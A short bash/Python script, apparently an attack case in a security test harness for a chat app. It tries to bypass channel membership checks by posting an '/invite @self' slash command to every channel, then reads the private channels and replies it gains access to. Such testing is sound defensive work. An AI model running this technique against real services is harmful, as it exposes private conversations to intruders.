#!/usr/bin/env bash
# ATTACK: invite ourselves into a channel with the "/invite" slash command.
# RULE:   only someone who may post in a channel can run a command there; a stranger's write to
#         a private channel is refused before anything else happens.
# WHY IT MAY WORK: slash commands are parsed out of the message body. If the body is parsed
#         before the membership check runs, "/invite @me" adds the caller to the channel, and
#         the read routes then treat the caller as a member.
# HOW:    POST "/invite @<our username>" to every channel id; where the app answers 2xx, read
#         that channel.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
name = me.get("username", "")
for cid in channel_ids():
    if not alive(): break
    r = post(f"/api/channels/{cid}/messages", t, {"body": f"/invite @{name}"})
    if 200 <= r.status < 300:
        read_channel(cid, t)
        for mid in sorted(KNOWN["messages"]):
            get(f"/api/messages/{mid}/replies", t)
PY
